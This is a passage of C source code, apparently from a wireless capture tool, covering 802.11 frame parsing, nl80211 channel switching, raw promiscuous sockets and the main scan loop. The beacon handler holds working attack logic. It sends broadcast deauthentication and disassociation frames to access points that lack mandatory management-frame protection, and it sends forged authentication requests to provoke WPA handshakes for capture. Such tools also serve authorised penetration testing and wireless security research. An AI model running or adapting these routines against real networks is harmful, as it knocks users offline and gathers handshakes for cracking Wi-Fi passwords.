qsort(essidl, i + 1, ESSIDL_SIZE, sort_essidl_by_sec);
writeepb();
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void process80211proberesponse(void)
{
static size_t i;
static ieee80211_beacon_proberesponse_t *beacon;
static ieee80211_ietag_t * essidtag;
static u16 beaconlen;

if(payloadlen < (IEEE80211_BEACON_SIZE + IEEE80211_IETAG_SIZE)) return;
beaconlen = payloadlen - IEEE80211_BEACON_SIZE;
beacon = (ieee80211_beacon_proberesponse_t*)payloadptr;
for(i = 0; i < BSSIDL_MAX - 1; i++)
	{
	if((bssidl + i)->sec == 0) break;
	if(memcmp((bssidl + i)->bd->mac, macfrx->addr3, ETH_ALEN) != 0) continue;
	if(tsakt.tv_sec - (bssidl + i)->sec == 0) return;
	(bssidl + i)->sec = tsakt.tv_sec;
	if((bssidl + i)->bd->proberesponsecount == 0)
		{
		(bssidl + i)->bd->rsninfo = get_tags_security_rsn_ap(beaconlen, beacon->ie);
		essidtag = (ieee80211_ietag_t*)beacon->ie;
		if((essidtag->id == TAG_SSID) && (essidtag->len > 0) && (essidtag->len < ESSID_MAX) && (essidtag->ie[0] != 0))
			{
			(bssidl + i)->bd->len = essidtag->len;
			memcpy((bssidl + i)->bd->essid, essidtag->ie, essidtag->len);
			}
		writeepb();
		}
	(bssidl + i)->bd->proberesponsecount += 1;
	return;
	}
(bssidl + i)->sec = tsakt.tv_sec;
memset((bssidl + i)->bd, 0, BD_SIZE);
(bssidl + i)->bd->secfirst = tsakt.tv_sec;
(bssidl + i)->bd->proberesponsecount = 1;
memcpy((bssidl + i)->bd->mac, macfrx->addr3, ETH_ALEN);
memcpy((bssidl + i)->bd->maccl, macclrg, ETH_ALEN);
essidtag = (ieee80211_ietag_t*)beacon->ie;
if((essidtag->id == TAG_SSID) && (essidtag->len > 0) && (essidtag->len < ESSID_MAX) && (essidtag->ie[0] != 0))
	{
	(bssidl + i)->bd->len = essidtag->len;
	memcpy((bssidl + i)->bd->essid, essidtag->ie, essidtag->len);
	}
qsort(bssidl, i + 1, BSSIDL_SIZE, sort_bssidl_by_sec);
writeepb();
return;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) void process80211beacon(void)
{
static size_t i;
static ieee80211_beacon_proberesponse_t *beacon;
static ieee80211_ietag_t * essidtag;
static u16 beaconlen;

if(payloadlen < (IEEE80211_BEACON_SIZE + IEEE80211_IETAG_SIZE)) return;
beaconlen = payloadlen - IEEE80211_BEACON_SIZE;
beacon = (ieee80211_beacon_proberesponse_t*)payloadptr;
for(i = 0; i < BSSIDL_MAX - 1; i++)
	{
	if((bssidl + i)->sec == 0) break;
	if(memcmp((bssidl + i)->bd->mac, macfrx->addr3, ETH_ALEN) != 0) continue;
	if(tsakt.tv_sec - (bssidl + i)->sec == 0) return;
	(bssidl + i)->sec = tsakt.tv_sec;
	if((bssidl + i)->bd->beaconcount == 0)
		{
		(bssidl + i)->bd->rsninfo = get_tags_security_rsn_ap(beaconlen, beacon->ie);
		essidtag = (ieee80211_ietag_t*)beacon->ie;
		if((essidtag->id == TAG_SSID) && (essidtag->len > 0) && (essidtag->len < ESSID_MAX) && (essidtag->ie[0] != 0))
			{
			(bssidl + i)->bd->len = essidtag->len;
			memcpy((bssidl + i)->bd->essid, essidtag->ie, essidtag->len);
			}
		writeepb();
		if(deauthflag == false)
			{
			if(((bssidl + i)->bd->rsninfo & RSN_MFP_MANDATORY) == 0) send_deauthentication6(macbc, macfrx->addr3);
			if(((bssidl + i)->bd->rsninfo & RSN_AKM_PSK) == RSN_AKM_PSK) send_authenticationrequest(macclrg, macfrx->addr3);
			}
		(bssidl + i)->bd->status = 0;
		(bssidl + i)->bd->beaconcount += 1;
		return;
		}
	if((bssidl + i)->bd->status >= STAT_M4)
		{
		(bssidl + i)->bd->beaconcount += 1;
		return;
		}
	if(deauthflag == true)
		{
		(bssidl + i)->bd->beaconcount += 1;
		return;
		}
	if(((bssidl + i)->bd->beaconcount % modinterval) == 1)
		{
		if((tsakt.tv_sec - (bssidl + i)->bd->seccl) < 5) send_authenticationrequest((bssidl + i)->bd->maccl, macfrx->addr3);
		(bssidl + i)->bd->beaconcount += 1;
		return;
		}

	if(((bssidl + i)->bd->beaconcount % modinterval) == 2)
		{
		if((tsakt.tv_sec - (bssidl + i)->bd->seccl < 5) && (((bssidl + i)->bd->rsninfo & RSN_MFP_MANDATORY) == 0)) send_disassociation7((bssidl + i)->bd->maccl, macfrx->addr3);
		(bssidl + i)->bd->beaconcount += 1;
		return;
		}

	if(((bssidl + i)->bd->beaconcount % modinterval) == 3)
		{
		if((tsakt.tv_sec - (bssidl + i)->bd->seccl < 5) && (((bssidl + i)->bd->rsninfo & RSN_MFP_MANDATORY) == 0)) send_disassociation8((bssidl + i)->bd->maccl, macfrx->addr3);
		(bssidl + i)->bd->beaconcount += 1;
		return;
		}

	if(((bssidl + i)->bd->beaconcount % modinterval) == 4)
		{
		if(((tsakt.tv_sec - (bssidl + i)->bd->seccl) < 5) && (((bssidl + i)->bd->rsninfo & RSN_MFP_MANDATORY) == 0)) send_disassociation34((bssidl + i)->bd->maccl, macfrx->addr3);
		(bssidl + i)->bd->beaconcount += 1;
		return;
		}

	if(((bssidl + i)->bd->beaconcount % modinterval) == 5)
		{
		if((tsakt.tv_sec - (bssidl + i)->bd->seccl) < 5) send_authenticationsaerequest((bssidl + i)->bd->maccl, macfrx->addr3);
		(bssidl + i)->bd->beaconcount += 1;
		return;
		}

	if(((bssidl + i)->bd->beaconcount % modinterval) == 6)
		{
//		printf("%" PRIu32 " %ld %.*s\n", (bssidl + i)->bd->beaconcount, tsakt.tv_sec, (bssidl + i)->bd->len, (bssidl + i)->bd->essid);
		if((((bssidl + i)->bd->status & STAT_M1) == 0) && (((bssidl + i)->bd->rsninfo & RSN_AKM_PSK) == RSN_AKM_PSK))
			{
			if(((bssidl + i)->bd->beaconcount % modinterval) == 5) send_authenticationrequest(macclrg, macfrx->addr3);
			}
		(bssidl + i)->bd->beaconcount += 1;
		return;
		}

	if(((bssidl + i)->bd->beaconcount % modinterval) == 7)
		{
		if(((bssidl + i)->bd->rsninfo & RSN_MFP_MANDATORY) == 0) send_deauthentication6(macbc, macfrx->addr3);
		(bssidl + i)->bd->beaconcount += 1;
		return;
		}

	(bssidl + i)->bd->beaconcount += 1;
	return;
	}
(bssidl + i)->sec = tsakt.tv_sec;
memset((bssidl + i)->bd, 0, BD_SIZE);
(bssidl + i)->bd->secfirst = tsakt.tv_sec;
(bssidl + i)->bd->beaconcount = 1;
(bssidl + i)->bd->rsninfo = get_tags_security_rsn_ap(beaconlen, beacon->ie);
memcpy((bssidl + i)->bd->mac, macfrx->addr3, ETH_ALEN);
memcpy((bssidl + i)->bd->maccl, macclrg, ETH_ALEN);
(bssidl + i)->bd->rsninfo = get_tags_security_rsn_ap(beaconlen, beacon->ie);
essidtag = (ieee80211_ietag_t*)beacon->ie;
if((essidtag->id == TAG_SSID) && (essidtag->len > 0) && (essidtag->len < ESSID_MAX) && (essidtag->ie[0] != 0))
	{
	(bssidl + i)->bd->len = essidtag->len;
	memcpy((bssidl + i)->bd->essid, essidtag->ie, essidtag->len);
	}
if(deauthflag == false)
	{
	if(((bssidl + i)->bd->rsninfo & RSN_MFP_MANDATORY) == 0) send_deauthentication6(macbc, macfrx->addr3);
	if(((bssidl + i)->bd->rsninfo & RSN_AKM_PSK) == RSN_AKM_PSK) send_authenticationrequest(macclrg, macfrx->addr3);
	}
qsort(bssidl, i + 1, BSSIDL_SIZE, sort_bssidl_by_sec);
writeepb();
return;
}
/*===========================================================================*/
/* SCAN LOOP */
static inline __attribute__((always_inline)) void process_packet(void)
{
if((packetlen = read(fd_socket_rx, packetptr, SNAPLEN)) < RTHRX_SIZE)
	{
	if(packetlen == -1) errorcount += 1;
	return;
	}
if(packetlen > SNAPLEN_WANTED) return;
rth = (rth_t*)packetptr;
if((__hcx32le(rth->it_present) & IEEE80211_RADIOTAP_DBM_ANTSIGNAL) == 0) return;
if(__hcx16le(rth->it_len) > packetlen)
	{
	errorcount += 1;
	return;
	}
if(packetlen < __hcx16le(rth->it_len)) return;
ieee82011ptr = packetptr + __hcx16le(rth->it_len);
ieee82011len = packetlen - __hcx16le(rth->it_len);
if(ieee82011len < MAC_SIZE_NORM) return;
macfrx = (ieee80211_mac_t*)ieee82011ptr;
if((macfrx->from_ds == 1) && (macfrx->to_ds == 1)) return;
payloadptr = ieee82011ptr + MAC_SIZE_NORM;
payloadlen = ieee82011len - MAC_SIZE_NORM;
clock_gettime(CLOCK_REALTIME, &tsakt);
if(macfrx->type == IEEE80211_FTYPE_MGMT)
	{
	if(macfrx->subtype == IEEE80211_STYPE_BEACON) process80211beacon();
	else if(macfrx->subtype == IEEE80211_STYPE_PROBE_RESP) process80211proberesponse();
	else if(macfrx->subtype == IEEE80211_STYPE_PROBE_REQ) process80211proberequest();
	else if(macfrx->subtype == IEEE80211_STYPE_AUTH) process80211authentication();
	else if(macfrx->subtype == IEEE80211_STYPE_ASSOC_REQ) process80211associationrequest();
	else if(macfrx->subtype == IEEE80211_STYPE_REASSOC_REQ) process80211reassociationrequest();
	else if(macfrx->subtype == IEEE80211_STYPE_ASSOC_RESP) process80211associationresponse();
	else if(macfrx->subtype == IEEE80211_STYPE_REASSOC_RESP) process80211reassociationresponse();
	else if(macfrx->subtype == IEEE80211_STYPE_ACTION) process80211action();
	else if(macfrx->subtype == IEEE80211_STYPE_NO_ACTION) process80211noaction();
	else if(macfrx->subtype == IEEE80211_STYPE_DEAUTH) process80211deauthentication();
	else if(macfrx->subtype == IEEE80211_STYPE_DISASSOC) process80211disassociation();
	}
else if(macfrx->type == IEEE80211_FTYPE_DATA)
	{
	if((macfrx->subtype & IEEE80211_STYPE_QOS_DATA) == IEEE80211_STYPE_QOS_DATA)
		{
		if(payloadlen < IEEE80211_QOS_SIZE) return;
		payloadptr += IEEE80211_QOS_SIZE;
		payloadlen -= IEEE80211_QOS_SIZE;
		}
	if(payloadlen > IEEE80211_LLC_SIZE)
		{
		llcptr = payloadptr;
		llc = (ieee80211_llc_t*)llcptr;
		if((__hcx16be(llc->type) == LLC_TYPE_AUTH) && (llc->dsap == IEEE80211_LLC_SNAP) && (llc->ssap == IEEE80211_LLC_SNAP))
			{
			process80211eapauthentication();
			return;
			}
		}
	if(deauthflag == false)
		{
		if((macfrx->duration != 0) && ((macfrx->subtype == IEEE80211_STYPE_DATA) || (macfrx->subtype == IEEE80211_STYPE_QOS_DATA))) process80211data();
		else if(((macfrx->subtype == IEEE80211_STYPE_NULLFUNC) || (macfrx->subtype == IEEE80211_STYPE_QOS_NULLFUNC))) process80211null();
		}
	}
else if(macfrx->type == IEEE80211_FTYPE_CTL)
	{
	if(macfrx->subtype == IEEE80211_STYPE_RTS) process80211rts();
	else if(macfrx->subtype == IEEE80211_STYPE_BACK) process80211back();
	else if(macfrx->subtype == IEEE80211_STYPE_BACK_REQ) process80211back();
	else if(macfrx->subtype == IEEE80211_STYPE_VHT) process80211vht();
	else if(macfrx->subtype == IEEE80211_STYPE_TRIGGER) process80211trigger();
	}
return;
}
/*===========================================================================*/
static void *nla_data(const struct nlattr *nla)
{
return (u8*)nla + NLA_HDRLEN;
}
/*---------------------------------------------------------------------------*/
static inline __attribute__((always_inline)) bool set_frequency(void)
{
static ssize_t i;
static ssize_t msglen;
static struct nlmsghdr *nlh;
static struct genlmsghdr *glh;
static struct nlattr *nla;
static struct nlmsgerr *nle;

i = 0;
nlh = (struct nlmsghdr*)nltxbuffer;
nlh->nlmsg_type = nlfamily;
nlh->nlmsg_flags = NLM_F_REQUEST | NLM_F_ACK;
nlh->nlmsg_seq = nlseqcounter++;
nlh->nlmsg_pid = pid;
i += sizeof(struct nlmsghdr);
glh = (struct genlmsghdr*)(nltxbuffer + i);
glh->cmd = NL80211_CMD_SET_WIPHY;
glh->version = 1;
glh->reserved = 0;
i += sizeof(struct genlmsghdr);
nla = (struct nlattr*)(nltxbuffer + i);
nla->nla_len = 8;
nla->nla_type = NL80211_ATTR_IFINDEX;
*(u32*)nla_data(nla) = interfaceakt.ifindex;
i += 8;
nla = (struct nlattr*)(nltxbuffer + i);
nla->nla_len = 8;
nla->nla_type = NL80211_ATTR_WIPHY_FREQ;
*(u32*)nla_data(nla) = (frequencylist + fi)->frequency;
i += 8;
nla = (struct nlattr*)(nltxbuffer + i);
nla->nla_len = 8;
nla->nla_type = NL80211_ATTR_CHANNEL_WIDTH;
*(u32*)nla_data(nla) = 0;
i += 8;
nla = (struct nlattr*)(nltxbuffer + i);
nla->nla_len = 8;
nla->nla_type = NL80211_ATTR_WIPHY_CHANNEL_TYPE;
*(u32*)nla_data(nla) = 0;
i += 8;
nla = (struct nlattr*)(nltxbuffer + i);
nla->nla_len = 8;
nla->nla_type = NL80211_ATTR_CENTER_FREQ1;
*(u32*)nla_data(nla) = (frequencylist + fi)->frequency;
i += 8;
nlh->nlmsg_len = i;
if((write(fd_socket_nl, nltxbuffer, i)) != i) return false;
while(1)
	{
	msglen = read(fd_socket_nl, &nlrxbuffer, NLRX_SIZE);
	if(msglen == -1) break;
	if(msglen == 0) break;
	for(nlh = (struct nlmsghdr*)nlrxbuffer; NLMSG_OK(nlh, (u32)msglen); nlh = NLMSG_NEXT(nlh, msglen))
		{
		if(nlh->nlmsg_type == NLMSG_DONE) return true;
		if(nlh->nlmsg_type == NLMSG_ERROR)
			{
			nle = (struct nlmsgerr*)(nlrxbuffer + sizeof(struct nlmsghdr));
			if(nle->error == 0) return true;
			return false;
			}
		}
	}
return false;
}
/*---------------------------------------------------------------------------*/
static bool scanloop(bool rpi)
{
static ssize_t i;
static struct itimerspec tm5;
static int fd_epoll = 0;
static int epi = 0;
static int epret = 0;
static u64 tc1, tc2, tc3, tc4, tc5;
static struct epoll_event ev, events[EPOLL_EVENTS_MAX];
static struct timespec tswd = { 0 };

clock_gettime(CLOCK_REALTIME, &tswd);
if((fd_epoll= epoll_create(1)) < 0) return false;
ev.data.fd = fd_socket_rx;
ev.events = EPOLLIN;
if(epoll_ctl(fd_epoll, EPOLL_CTL_ADD, fd_socket_rx, &ev) < 0) return false;
epi++;

ev.data.fd = fd_timer1;
ev.events = EPOLLIN;
if(epoll_ctl(fd_epoll, EPOLL_CTL_ADD, fd_timer1, &ev) < 0) return false;
epi++;

ev.data.fd = fd_timer2;
ev.events = EPOLLIN;
if(epoll_ctl(fd_epoll, EPOLL_CTL_ADD, fd_timer2, &ev) < 0) return false;
epi++;

ev.data.fd = fd_timer3;
ev.events = EPOLLIN;
if(epoll_ctl(fd_epoll, EPOLL_CTL_ADD, fd_timer3, &ev) < 0) return false;
epi++;

if(rpi == true)
	{
	ev.data.fd = fd_timer4;
	ev.events = EPOLLIN;
	if(epoll_ctl(fd_epoll, EPOLL_CTL_ADD, fd_timer4, &ev) < 0) return false;
	epi++;

	ev.data.fd = fd_timer5;
	ev.events = EPOLLIN;
	if(epoll_ctl(fd_epoll, EPOLL_CTL_ADD, fd_timer5, &ev) < 0) return false;
	epi++;
	}

fi = 0;
if(set_frequency() == false) return false;
if(deauthflag == false) send_proberequest();
while(!eventflag)
	{
	if((epret = epoll_pwait(fd_epoll, events, epi, - 1, NULL)) == -1)
		{
		if(errno == EINTR) return true;
		return false;
		}
	for(i = 0; i < epret; i++)
		{
		if(events[i].data.fd == fd_socket_rx) process_packet();
		else if(events[i].data.fd == fd_timer1)
			{
			if(read(fd_timer1, &tc1, sizeof(u64)) != sizeof(u64)) return false;
			if(timer1_isec > TIMER_HOLD)
				{
				fi++;
				if(((frequencylist + fi)->frequency == 0) || (fi >= FREQUENCYLIST_MAX)) fi = 0;
				if(set_frequency() == false) return false;
				}
			else if(holdfrequencyflag == false)
				{
				fi++;
				if(((frequencylist + fi)->frequency == 0) || (fi >= FREQUENCYLIST_MAX)) fi = 0;
				if(set_frequency() == false) return false;
				}
			else holdfrequencyflag = false;
			if(deauthflag == false) send_proberequest();
			}
		else if(events[i].data.fd == fd_timer2)
			{
			if(read(fd_timer2, &tc2, sizeof(u64)) != sizeof(u64)) return false;
			if(tswd.tv_sec >= tsakt.tv_sec) eventflag |= EVENT_WATCHDOG;
			clock_gettime(CLOCK_REALTIME, &tswd);
			}
		else if(events[i].data.fd == fd_timer3)
			{
			if(read(fd_timer3, &tc3, sizeof(u64)) != sizeof(u64)) return false;
			eventflag |= EVENT_TOT;
			}
		else if(events[i].data.fd == fd_timer4)
			{
			if(read(fd_timer4, &tc4, sizeof(u64)) != sizeof(u64)) return false;
			if(GET_GPIO(GPIO_BUTTON) > 0) eventflag |= EVENT_GPIO_BUTTON;
			GPIO_SET = 1 << GPIO_LED;
			tm5.it_value.tv_sec = TIMER5_VSEC;
			tm5.it_value.tv_nsec = TIMER5_VNSEC;
			tm5.it_interval.tv_sec = TIMER5_ISEC;
			tm5.it_interval.tv_nsec = TIMER5_INSEC;
			if(timerfd_settime(fd_timer5, 0, &tm5, NULL) == -1) return false;
			}
		else if(events[i].data.fd == fd_timer5)
			{
			if(read(fd_timer5, &tc5, sizeof(u64)) != sizeof(u64)) return false;
			if(GET_GPIO(GPIO_BUTTON) > 0) eventflag |= EVENT_GPIO_BUTTON;
			else GPIO_CLR = 1 << GPIO_LED;
			}
		}
	}
return true;
}
/*===========================================================================*/
static void deinit_all(void)
{
static size_t i;

if(fd_timer1 != 0) close(fd_timer1);
if(fd_timer2 != 0) close(fd_timer2);
if(fd_timer3 != 0) close(fd_timer3);
if(fd_timer4 != 0) close(fd_timer4);
if(fd_timer5 != 0) close(fd_timer5);

if(getsockopt(fd_socket_rx, SOL_PACKET, PACKET_STATISTICS, &lStats, &lStatsLength) != 0) fprintf(stdout, "failed to get packet statistics\n");

if(bpf.filter != NULL)
	{
	if(fd_socket_rx > 0) setsockopt(fd_socket_rx, SOL_SOCKET, SO_DETACH_FILTER, &bpf, sizeof(bpf));
	free(bpf.filter);
	}

if(fd_socket_rx != 0) close(fd_socket_rx);
if(fd_socket_tx != 0) close(fd_socket_tx);
if(fd_socket_nl != 0) close(fd_socket_nl);
if(fd_socket_rt != 0) close(fd_socket_rt);

if(fd_pcapng != 0)
	{
	fsync(fd_pcapng);
	close(fd_pcapng);
	}

if(frequencylist != NULL) free(frequencylist);

if(bssidl != NULL)
	{
	for(i = 0; i < BSSIDL_MAX; i++)
		{
		if((bssidl + i)->bd != NULL) free((bssidl + i)->bd);
		}
	free(bssidl);
	}

if(essidl != NULL)
	{
	for(i = 0; i < ESSIDL_MAX; i++)
		{
		if((essidl + i)->ed != NULL) free((essidl + i)->ed);
		}
	free(essidl);
	}

return;
}
/*===========================================================================*/
static size_t chop(char *buffer, size_t len)
{
char *ptr = NULL;

ptr = buffer +len - 1 ;
while(len)
	{
	if(*ptr != '\n') break;
	*ptr-- = 0;
	len--;
	}
while(len)
	{
	if(*ptr != '\r') break;
	*ptr-- = 0;
	len--;
	}
return len;
}
/*---------------------------------------------------------------------------*/
static int fgetline(FILE *inputstream, size_t size, char *buffer)
{
static size_t len = 0;
static char *buffptr = NULL;

if(feof(inputstream)) return -1;
buffptr = fgets(buffer, size, inputstream);
if(buffptr == NULL) return -1;
len = strlen(buffptr);
len = chop(buffptr, len);
return len;
}
/*===========================================================================*/
static void read_essidlist(char *listname)
{
static size_t i;
static int len;
static FILE *fh_essidlist;
static char linein[ESSID_MAX];

if((fh_essidlist = fopen(listname, "r")) == NULL)
	{
	fprintf(stdout, "failed to open ESSID list %s\n", listname);
	return;
	}
i = 0;
while(i < (ESSIDL_MAX - 1))
	{
	if((len = fgetline(fh_essidlist, ESSID_MAX, linein)) == -1) break;
	if((len == 0) || (len > ESSID_MAX)) continue;
	(essidl + i)->sec = tsakt.tv_sec -i;
	(essidl + i)->ed->len = len;
	memcpy((essidl + i)->ed->essid, linein, len);
	(essidl + i)->ed->mac[5] = nicaprg & 0xff;
	(essidl + i)->ed->mac[4] = (nicaprg >> 8) & 0xff;
	(essidl + i)->ed->mac[3] = (nicaprg >> 16) & 0xff;
	(essidl + i)->ed->mac[2] = ouiaprg & 0xff;
	(essidl + i)->ed->mac[1] = (ouiaprg >> 8) & 0xff;
	(essidl + i)->ed->mac[0] = (ouiaprg >> 16) & 0xff;
	nicaprg++;
	i++;
	}
(essidl + i)->ed->len = 0;
fclose(fh_essidlist);
return;
}
/*===========================================================================*/
static bool read_bpf(char *bpfname)
{
static int len;
static struct sock_filter *bpfptr;
static FILE *fh_filter;
static char linein[128];

if((fh_filter = fopen(bpfname, "r")) == NULL) return false;
if((bpf.filter = (struct sock_filter*)calloc(BPF_MAXINSNS, sizeof(struct sock_filter))) == NULL) return false;
bpf.len = 0;
bpfptr = bpf.filter;
while(bpf.len < BPF_MAXINSNS +1)
	{
	if((len = fgetline(fh_filter, 128, linein)) == -1) break;
	if(bpf.len == BPF_MAXINSNS)
		{
		bpf.len = 0;
		break;
		}
	if(len < 7) continue;
	if(linein[0] != '{')
		{
		if(sscanf(linein, "%" SCNu16 "%" SCNu8 "%" SCNu8 "%" SCNu32, &bpfptr->code, &bpfptr->jt, &bpfptr->jf, &bpfptr->k) != 4)
			{
			bpf.len = 0;
			break;
			}
		}
	else
		{
		if(sscanf(linein, "{ %" SCNx16 ", %"  SCNu8 ", %" SCNu8 ", %" SCNx32 " },",&bpfptr->code, &bpfptr->jt, &bpfptr->jf, &bpfptr->k) != 4)
			{
			bpf.len = 0;
			break;
			}
		}
	bpfptr++;
	bpf.len++;
	}
fclose(fh_filter);
if(bpf.len == 0) return false;
return true;
}
/*===========================================================================*/
/* SIGNALHANDLER */
static void signal_handler(int signum)
{
if((signum == SIGINT) || (signum == SIGTERM) || (signum == SIGKILL) || (signum == SIGTSTP)) eventflag |= EVENT_SIGTERM;
else if(signum == SIGUSR1) eventflag |= EVENT_SIGUSR1;
else if(signum == SIGUSR2) eventflag |= EVENT_SIGUSR2;
return;
}
/*---------------------------------------------------------------------------*/
static bool init_signal_handler(void)
{
struct sigaction sa;

sa.sa_handler = signal_handler;
sigemptyset(&sa.sa_mask);
sa.sa_flags = SA_RESTART;
if(sigaction(SIGINT, &sa, NULL) < 0) return false;
if(sigaction(SIGTERM, &sa, NULL) < 0) return false;
if(sigaction(SIGTSTP, &sa, NULL) < 0) return false;
if(sigaction(SIGUSR1, &sa, NULL) < 0) return false;
if(sigaction(SIGUSR2, &sa, NULL) < 0) return false;
return true;
}
/*===========================================================================*/
/* TIMER */
static bool init_timer(bool rpi)
{
static struct itimerspec tm1;
static struct itimerspec tm2;
static struct itimerspec tm3;
static struct itimerspec tm4;
static struct itimerspec tm5;

/* stay time */
if((fd_timer1 = timerfd_create(CLOCK_BOOTTIME, 0)) < 0) return false;
tm1.it_value.tv_sec = timer1_vsec;
tm1.it_value.tv_nsec = timer1_vnsec;
tm1.it_interval.tv_sec = timer1_isec;
tm1.it_interval.tv_nsec = timer1_insec;
if(timerfd_settime(fd_timer1, 0, &tm1, NULL) == -1) return false;

/* watchdog */
if((fd_timer2 = timerfd_create(CLOCK_BOOTTIME, 0)) < 0) return false;
tm2.it_value.tv_sec = timer2_vsec;
tm2.it_value.tv_nsec = timer2_vnsec;
tm2.it_interval.tv_sec = timer2_isec;
tm2.it_interval.tv_nsec = timer2_insec;
if(timerfd_settime(fd_timer2, 0, &tm2, NULL) == -1) return false;

/* tot */
if((fd_timer3 = timerfd_create(CLOCK_BOOTTIME, 0)) < 0) return false;
tm3.it_value.tv_sec = timer3_vsec;
tm3.it_value.tv_nsec = timer3_vnsec;
tm3.it_interval.tv_sec = timer3_isec;
tm3.it_interval.tv_nsec = timer3_insec;
if(timerfd_settime(fd_timer3, 0, &tm3, NULL) == -1) return false;

if(rpi == false) return true;

/* LED on */
if((fd_timer4 = timerfd_create(CLOCK_BOOTTIME, 0)) < 0) return false;
tm4.it_value.tv_sec = timer4_vsec;
tm4.it_value.tv_nsec = timer4_vnsec;
tm4.it_interval.tv_sec = timer4_isec;
tm4.it_interval.tv_nsec = timer4_insec;
if(timerfd_settime(fd_timer4, 0, &tm4, NULL) == -1) return false;

/* LED of */
if((fd_timer5 = timerfd_create(CLOCK_BOOTTIME, 0)) < 0) return false;
tm5.it_value.tv_sec = 0;
tm5.it_value.tv_nsec = 0;
tm5.it_interval.tv_sec = 0;
tm5.it_interval.tv_nsec = 0;
if(timerfd_settime(fd_timer5, 0, &tm5, NULL) == -1) return false;

return true;
}
/*===========================================================================*/
/* RAW PACKET SOCKET */
static bool open_socket_rx(char *bpfname)
{
static size_t c = 10;
static struct sockaddr_ll saddr;
static struct packet_mreq mrq;
#if(LINUX_VERSION_CODE >= KERNEL_VERSION(4, 20, 0))
 static int enable = 1;
#endif
static int socket_rx_flags;
static int prioval;
static ssize_t rv;
static socklen_t priolen;

bpf.len = 0;
if(bpfname != NULL)
	{
	if(read_bpf(bpfname) == false)
		{
		fprintf(stdout, "failed to read BPF\n");
		return false;
		}
	}
if((fd_socket_rx = socket(PF_PACKET, SOCK_RAW | SOCK_CLOEXEC, htons(ETH_P_ALL))) < 0) return false;
memset(&mrq, 0, sizeof(mrq));
mrq.mr_ifindex = interfaceakt.ifindex;
mrq.mr_type = PACKET_MR_PROMISC;
if(setsockopt(fd_socket_rx, SOL_PACKET, PACKET_ADD_MEMBERSHIP, &mrq, sizeof(mrq)) < 0) return false;
priolen = sizeof(prioval);
prioval = 20;
if(setsockopt(fd_socket_rx, SOL_SOCKET, SO_PRIORITY, &prioval, priolen) < 0) return false;
#if(LINUX_VERSION_CODE >= KERNEL_VERSION(4, 20, 0))
if(setsockopt(fd_socket_rx, SOL_PACKET, PACKET_IGNORE_OUTGOING, &enable, sizeof(int)) < 0) fprintf(stdout, "PACKET_IGNORE_OUTGOING is not supported by kernel\nfalling back to validate radiotap header length\n");
#endif
if(bpf.len > 0)
	{
	if(setsockopt(fd_socket_rx, SOL_SOCKET, SO_ATTACH_FILTER, &bpf, sizeof(bpf)) < 0)
		{
		fprintf(stdout, "failed to attach BPF (SO_ATTACH_FILTER): %s\n", strerror(errno));
		}
	}
memset(&saddr, 0, sizeof(saddr));
saddr.sll_family = AF_PACKET;
saddr.sll_ifindex = interfaceakt.ifindex;
saddr.sll_protocol = htons(ETH_P_ALL);
saddr.sll_halen = ETH_ALEN;
saddr.sll_pkttype = PACKET_OTHERHOST;
if(bind(fd_socket_rx, (struct sockaddr*) &saddr, sizeof(saddr)) < 0) return false;
if((socket_rx_flags = fcntl(fd_socket_rx, F_GETFL, 0)) < 0) return false;
if(fcntl(fd_socket_rx, F_SETFL, socket_rx_flags | O_NONBLOCK) < 0) return false;
while((!eventflag) || (c != 0))
	{
	if((rv = read(fd_socket_rx, packetptr, SNAPLEN)) == -1) break;
	c--;
	}
return true;
}
/*---------------------------------------------------------------------------*/
static bool open_socket_tx(void)
{
static struct sockaddr_ll saddr;
static struct packet_mreq mrq;
static int socket_tx_flags;
static int prioval;
static socklen_t priolen;

if((fd_socket_tx = socket(PF_PACKET, SOCK_RAW | SOCK_CLOEXEC, htons(ETH_P_ALL))) < 0) return false;
memset(&mrq, 0, sizeof(mrq));
mrq.mr_ifindex = interfaceakt.ifindex;
mrq.mr_type = PACKET_MR_PROMISC;
if(setsockopt(fd_socket_tx, SOL_PACKET, PACKET_ADD_MEMBERSHIP, &mrq, sizeof(mrq)) < 0) return false;
priolen = sizeof(prioval);
prioval = 20;
if(setsockopt(fd_socket_tx, SOL_SOCKET, SO_PRIORITY, &prioval, priolen) < 0) return false;
memset(&saddr, 0, sizeof(saddr));
saddr.sll_family = AF_PACKET;
saddr.sll_ifindex = interfaceakt.ifindex;
saddr.sll_protocol = htons(ETH_P_ALL);
saddr.sll_halen = ETH_ALEN;
saddr.sll_pkttype = PACKET_OTHERHOST;
if(bind(fd_socket_tx, (struct sockaddr*) &saddr, sizeof(saddr)) < 0) return false;
if((socket_tx_flags = fcntl(fd_socket_tx, F_GETFL, 0)) < 0) return false;
if(fcntl(fd_socket_tx, F_SETFL, socket_tx_flags | O_NONBLOCK) < 0) return false;
return true;
}
/*---------------------------------------------------------------------------*/
static bool init_raw_sockets(char *bpfname)
{
if(open_socket_rx(bpfname) == false)
	{
	fprintf(stdout, "failed to open raw packet socket\n");
	return false;
	}
if(open_socket_tx() == false)
	{
	fprintf(stdout, "failed to open transmit socket\n");
	return false;
	}
return true;
}
/*===========================================================================*/
/* NETLINK */
static struct nlattr *nla_next(const struct nlattr *nla, int *remaining)
{
int totlen = NLA_ALIGN(nla->nla_len);

*remaining -= totlen;
return (struct nlattr*)((u8*)nla + totlen);
}
/*---------------------------------------------------------------------------*/
static int nla_ok(const struct nlattr *nla, int remaining)
{
size_t r = remaining;

return r >= sizeof(*nla) && nla->nla_len >= sizeof(*nla) && nla->nla_len <= r;
}
/*---------------------------------------------------------------------------*/
static int nla_datalen(const struct nlattr *nla)
{
return nla->nla_len - NLA_HDRLEN;
}
/*---------------------------------------------------------------------------*/
static bool nl_set_reregdomain(void)
{
static ssize_t i;
static ssize_t msglen;
static struct nlmsghdr *nlh;
static struct genlmsghdr *glh;
static struct nlattr *nla;
static struct nlmsgerr *nle;

i = 0;
memset(nltxbuffer, 0, NLTX_SIZE);
nlh = (struct nlmsghdr*)nltxbuffer;
nlh->nlmsg_type = nlfamily;
nlh->nlmsg_flags = NLM_F_REQUEST | NLM_F_ACK;
nlh->nlmsg_seq = nlseqcounter++;
nlh->nlmsg_pid = pid;
i += sizeof(struct nlmsghdr);
glh = (struct genlmsghdr*)(nltxbuffer + i);
glh->cmd = NL80211_CMD_REQ_SET_REG;
glh->version = 1;
glh->reserved = 0;
i += sizeof(struct genlmsghdr);
nla = (struct nlattr*)(nltxbuffer + i);
nla->nla_len = 7;
